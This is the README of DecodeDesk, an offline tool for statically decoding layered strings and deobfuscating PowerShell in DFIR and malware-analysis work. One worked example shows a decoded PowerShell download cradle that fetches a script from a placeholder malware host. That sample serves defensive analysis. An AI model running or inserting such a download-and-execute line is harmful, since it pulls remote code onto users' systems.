# DecodeDesk

[![tests](https://github.com/gouthamx67/decodedesk/actions/workflows/tests.yml/badge.svg)](https://github.com/gouthamx67/decodedesk/actions/workflows/tests.yml)
[![Python 3.11+](https://img.shields.io/badge/python-3.11%2B-blue.svg)](https://www.python.org/downloads/)
[![License: MIT](https://img.shields.io/badge/license-MIT-green.svg)](LICENSE)

DecodeDesk is a self-contained, offline workbench for peeling apart layered strings and statically deobfuscating PowerShell. It is built for DFIR triage, malware-analysis practice, CTF write-ups, and anyone who needs a reliable answer to: **what is this blob hiding, and how many layers deep does it go?**

DecodeDesk never executes the content it analyzes. It performs deterministic string transformations, builds a confidence-scored transform tree, extracts indicators at every layer, and presents the result as text, Markdown, JSON, or a local single-page web UI.

![DecodeDesk web UI showing a decoded URL-encoded PowerShell one-liner](docs/decodedesk-ui.png)

[Read the full build write-up](docs/how-i-built-decodedesk.md)

## Quick Start

Choose one option. Both run entirely on your machine.

### Option 1: Docker (no Python setup)

Requires Docker Desktop or Docker Engine.

```bash
git clone https://github.com/gouthamx67/decodedesk.git
cd decodedesk
docker build -t decodedesk .
docker run --rm -p 8000:8000 decodedesk
```

Open **http://127.0.0.1:8000**. Press `Ctrl+C` to stop.

Run a CLI decode instead:

```bash
docker run --rm decodedesk decode "SGVsbG8sIHdvcmxkIQ=="
```

### Option 2: Python

Requires Python 3.11 or newer. If `python3.11` is not available, use your 3.11+ interpreter (`python3`, `python3.12`, or `python`).

macOS / Linux:

```bash
git clone https://github.com/gouthamx67/decodedesk.git
cd decodedesk
python3.11 -m venv .venv
source .venv/bin/activate
python -m pip install -e .
decodedesk serve
```

Windows PowerShell:

```powershell
git clone https://github.com/gouthamx67/decodedesk.git
cd decodedesk
py -3.11 -m venv .venv
.\.venv\Scripts\Activate.ps1
python -m pip install -e .
decodedesk serve
```

If PowerShell blocks activation, run `Set-ExecutionPolicy -Scope Process Bypass` first.

Open **http://127.0.0.1:8000**. Press `Ctrl+C` to stop.

Try the CLI in the same terminal:

```bash
decodedesk decode "SGVsbG8sIHdvcmxkIQ=="
```

## Highlights

- Recursive decoding with bounded branching, cycle detection, entropy-collapse detection, and a global node cap.
- Transform tree with confidence decay, depth, stop reasons, and per-node metadata.
- Static PowerShell cleanup for encoded commands, IEX wrappers, backtick noise, string reconstruction, call operators, and common launcher prefixes.
- IOC extraction for URLs, domains, IPv4 addresses, hashes, email addresses, Windows/UNC paths, registry keys, and base64 blobs.
- Entropy summary for the input and the strongest decode path.
- XOR single-byte brute force that ranks the top five candidates and never silently chooses a winner.
- Offline FastAPI UI and API with no CDN dependencies, no external calls, and no execution path.
- Deterministic fixtures and exact JSON golden tests on Python 3.11 through 3.13.

## Safety Model

- No decoded content is executed, evaluated, imported, or passed to a shell.
- No outbound network requests are made by the decoder.
- The optional web server binds to `127.0.0.1` by default and serves one local HTML file plus JSON endpoints.
- Input is capped at 1,000,000 bytes.
- Decompression is capped at 2,000,000 output bytes.
- XOR brute force is capped at 8,192 input bytes.
- Tree size defaults to 300 nodes and can be lowered with `--max-nodes`.
- Recursion depth defaults to 4 and is limited to 10.
- All analysis is static and deterministic.

## Development Setup

For editable development and the full test suite:

```bash
python3.11 -m venv .venv
source .venv/bin/activate
python -m pip install -e ".[dev]"
python -m pytest
```

For the runtime package only:

```bash
python -m pip install .
```

## Deployment

The included container listens on `8000` by default, honors `PORT`, runs as a non-root user, and exposes `/api/health` for platform health checks.

A Render blueprint is included for one-click deployment:

[![Deploy to Render](https://render.com/images/deploy-to-render-button.svg)](https://render.com/deploy?repo=https://github.com/gouthamx67/decodedesk)

## CLI

```bash
# Literal string
decodedesk decode "SGVsbG8sIHdvcmxkIQ=="

# File input
decodedesk decode --file tests/fixtures/chain_b64_gzip.txt --depth 5

# Standard input
printf '%s' '48656c6c6f' | decodedesk decode --stdin --json

# Markdown report
decodedesk decode --file tests/fixtures/chain_url_ps.txt --depth 5 \
  --markdown-out report.md

# Disable the PowerShell pass
decodedesk decode --file tests/fixtures/ps_char_join.txt --no-powershell

# Local web UI
decodedesk serve --host 127.0.0.1 --port 8000
```

Useful flags:

| Flag | Purpose |
| --- | --- |
| `--depth N` | Maximum transform depth, 1-10, default 4 |
| `--max-nodes N` | Global node limit, default 300 |
| `--json` | Emit one JSON object |
| `--markdown` | Emit a Markdown report |
| `--markdown-out PATH` | Write a Markdown report to a file |
| `--no-powershell` | Disable static PowerShell cleanup |
| `--file PATH` | Read raw bytes from a file |
| `--stdin` | Read raw bytes from standard input |
| `--version` | Print the version |

## Web UI and API

```bash
decodedesk serve
# DecodeDesk UI: http://127.0.0.1:8000
```

The UI accepts pasted text, shows the transform tree, cleaned PowerShell, IOC filters, entropy bars, JSON copy, and Markdown download. It loads no external JavaScript, CSS, fonts, or images.

API endpoints:

| Method | Path | Purpose |
| --- | --- | --- |
| `GET` | `/` | Single-page UI |
| `GET` | `/api/health` | Version and offline status |
| `POST` | `/api/decode` | JSON analysis |
| `POST` | `/api/markdown` | Markdown report |

`POST /api/decode` accepts:

```json
{
  "input": "SGVsbG8sIHdvcmxkIQ==",
  "depth": 4,
  "powershell": true
}
```

Docs, ReDoc, and OpenAPI are intentionally disabled so the UI has no Swagger CDN dependency.

## JSON Shape

The top-level object is stable and intentionally small:

```json
{
  "input": "...",
  "tree": {},
  "iocs": [],
  "entropy_summary": {}
}
```

Each tree node includes `id`, `depth`, `transform`, `label`, `detail`, `output`, `output_encoding`, `bytes`, `entropy`, `printable_ratio`, `english_likeness`, `confidence`, `local_confidence`, `stop_reason`, `notes`, node-level `iocs`, and `children`. XOR nodes add `xor_candidates`; PowerShell nodes add `powershell`.

## Supported Transforms

| Transform | Typical input | Detection and notes |
| --- | --- | --- |
| `base64` | `SGVsbG8=` | Standard alphabet, length/padding checks, printable or plausible decoded payload |
| `base64url` | URL-safe alphabet | `-` and `_` normalized before decoding |
| `hex` | `48656c6c6f` | Even-length hexadecimal payload with plausible decoded text |
| `url_percent` | `Hello%20world` | Decodes percent escapes |
| `html_entities` | `&lt;div&gt;` | Named and numeric entities |
| `char_codes_decimal` | `72 101 108` | Space-separated decimal code points |
| `char_codes_octal` | `0110 0145` | Space-separated octal code points |
| `hex_escapes` | `\x48\x65` | Backslash-x byte escapes |
| `unicode_escapes` | `\u0048\u0065` | Backslash-u UTF-16 code units |
| `rot13` | `Uryyb` | Requires a meaningful English or structure gain |
| `reverse` | `!kseD` | Reverses the trimmed payload when readability improves |
| `gzip_inflate` | gzip magic bytes | Bounded decompression |
| `zlib_inflate` | zlib header | Bounded decompression |
| `xor_bruteforce` | Non-printable bytes | Top five single-byte keys, ranked, never auto-selected |
| `powershell_deobfuscate` | Obfuscated PowerShell | Static cleanup; terminal transform |

## Confidence and Tree Heuristics

DecodeDesk is deliberately conservative about certainty.

- Root confidence is `1.0`.
- A child's confidence is `local * (0.62 + 0.38 * parent)`.
- Candidates below `0.33` local confidence are discarded.
- At most four children are explored per node.
- Repeated layers are rejected by a cycle guard.
- Entropy collapse stops a branch.
- The global node cap marks the result as truncated.
- XOR nodes are capped at `0.65` confidence and stop for manual review.
- XOR output is suppressed when another strong transform exists, because brute force is inherently ambiguous.
- Base64 and other transforms require plausibility checks rather than accepting every syntactically valid blob.

The entropy summary names the path that DecodeDesk considers the strongest decode chain, while the full tree preserves alternative branches.

## IOC Extraction

IOCs are extracted at every decoded layer and merged, so each indicator records the layers where it appeared:

- URLs
- Domains
- IPv4 addresses
- SHA-256, SHA-1, and MD5 hashes
- Email addresses
- Windows and UNC paths, including quoted paths with spaces
- Registry keys
- Base64 blobs

Percent-encoded fragments are not misread as domains, and base64 strings that are merely the parent of another analyzed layer are skipped as redundant IOCs. Layer labels look like `1:base64` or `2:powershell_deobfuscate`.

## Static PowerShell Deobfuscation

The PowerShell pass is a parser-free, deterministic cleanup pipeline. It never invokes PowerShell.

Covered patterns include:

- `-EncodedCommand` with UTF-16LE base64
- `[Convert]::FromBase64String(...)`
- `[Text.Encoding]::UTF8.GetString(...)` and related encoding wrappers
- IEX and `Invoke-Expression` wrappers, including member-chain forms
- Backtick noise inserted inside tokens
- String concatenation with `+`
- `[char]` code-point expressions
- `[char[]](...)` arrays
- `-join` expressions
- `-f` format strings
- `-replace` noise removal
- Call operator `&` around constant strings
- Common `powershell.exe` / `pwsh` launcher and non-executing flags

Each transform records the action, explanation, and before/after snapshots. The cleaned script is displayed for review only.

## ATT&CK Mapping

| Technique | ID | Relevance |
| --- | --- | --- |
| Obfuscated Files or Information | T1027 | Layered encodings and encoded payloads |
| Command Obfuscation | T1027.010 | Encoded PowerShell commands and string reconstruction |
| Deobfuscate/Decode Files or Information | T1140 | Base64, hex, compression, and chained decoding |
| PowerShell | T1059.001 | PowerShell launcher and IEX analysis |

## Worked Examples

All three examples use checked-in fixtures and can be reproduced after installation.

### 1. Base64 to gzip to a nested payload

```bash
decodedesk decode --file tests/fixtures/chain_b64_gzip.txt --depth 5
```

Observed result:

- Main chain: `input -> base64 -> gzip_inflate`
- Final payload: `Nested payload: https://cdn.example.org/stage2.bin from 203.0.113.42`
- IOCs: URL `https://cdn.example.org/stage2.bin`, domain `cdn.example.org`, IPv4 `203.0.113.42`
- Entropy: `5.3419 -> 4.6515` bits/byte

### 2. Hex to base64 with mixed indicators

```bash
decodedesk decode --file tests/fixtures/chain_hex_b64.txt --depth 5
```

Observed result:

- Main chain: `input -> hex -> base64`
- Final payload: `Hex then base64: https://example.org/nested and admin@example.net`
- IOCs: URL `https://example.org/nested`, domain `example.org`, email `admin@example.net`
- Entropy: `3.3945 -> 4.2349` bits/byte

### 3. URL-encoded PowerShell one-liner

```bash
decodedesk decode --file tests/fixtures/chain_url_ps.txt --depth 5
```

Observed result:

- Main chain: `input -> url_percent -> powershell_deobfuscate`
- Cleaned script: `(New-Object Net.WebClient).DownloadString('http://malware.example.com/oneliner.ps1')`
- Static transforms: `decode_encoded_command`, `unwrap_iex`, `strip_launcher`
- IOCs: URL `http://malware.example.com/oneliner.ps1`, domain `malware.example.com`
- Entropy: `4.7279 -> 4.7246` bits/byte

## Tests and Fixtures

```bash
python -m pytest
```

The repository contains 19 deterministic fixtures:

- 14 individual transform fixtures
- 3 chained-layer fixtures
- 2 PowerShell obfuscation fixtures

Exact golden JSON files are stored under `tests/golden/`. Negative tests cover plain English, random bytes, random hex, benign PowerShell mentions, short base64, and low-confidence XOR output. The suite also includes CLI, API, report, security, and compressed-payload boundary tests.

Current local result: **97 tests passing** with **83% statement coverage** on Python 3.11. CI runs the suite on Python 3.11, 3.12, and 3.13.

Regenerate fixtures:

```bash
python scripts/build_fixtures.py
```

Regenerate golden files after an intentional output change:

```bash
python scripts/regenerate_goldens.py
```

## Limitations and False Positives

- Heuristics are not a malware verdict. A decoded string can be benign, and a benign string can resemble an encoded blob.
- Very short base64 values such as `test` are valid decodes; confidence is shown rather than hidden.
- Random binary data can produce a low-confidence XOR node. Review the ranked keys manually.
- Decimal/octal/escape char-code decoding requires the expected delimiters and lengths; unusual formatting may not trigger.
- Obfuscation built from multiple partial fragments may need manual reconstruction beyond the covered PowerShell patterns.
- The PowerShell engine is intentionally static. It handles common one-liners and reconstruction patterns, not arbitrary control-flow deobfuscation.
- IOC regexes are conservative but can over- or under-match unusual paths, hosts, and hash-like tokens.
- Compressed payloads above the decompression cap stop safely instead of expanding further.
- Domain and URL extraction may report a truncated URL when a decoded value contains a literal space.
- No analysis is transmitted anywhere. If you run the server on a non-loopback interface, you are responsible for network exposure.

## Project Structure

```text
src/decodedesk/
  cli.py            CLI and serve command
  core.py           recursive build, confidence, IOC layering, entropy summary
  decoders.py       string transforms and XOR ranking
  entropy.py        entropy and plausibility heuristics
  iocs.py           IOC extraction, validation, and merging
  models.py         dataclasses and JSON serialization
  powershell.py     static PowerShell cleanup
  report.py         text, Markdown, and JSON reports
  server.py         FastAPI app and security headers
  static/index.html single-page offline UI

scripts/
  build_fixtures.py       deterministic fixture generator
  regenerate_goldens.py   exact golden JSON generator

tests/
  fixtures/               19 input samples
  golden/                 exact JSON expectations
  test_*.py               unit, integration, CLI, API, and golden tests

docs/
  decodedesk-ui.png       UI screenshot
  how-i-built-decodedesk.md  design and engineering write-up

Dockerfile                non-root runtime image with health check
docker-entrypoint.sh      defaults to serve, passes through CLI commands
render.yaml               Render deployment blueprint
```

## License

MIT. See `LICENSE`.
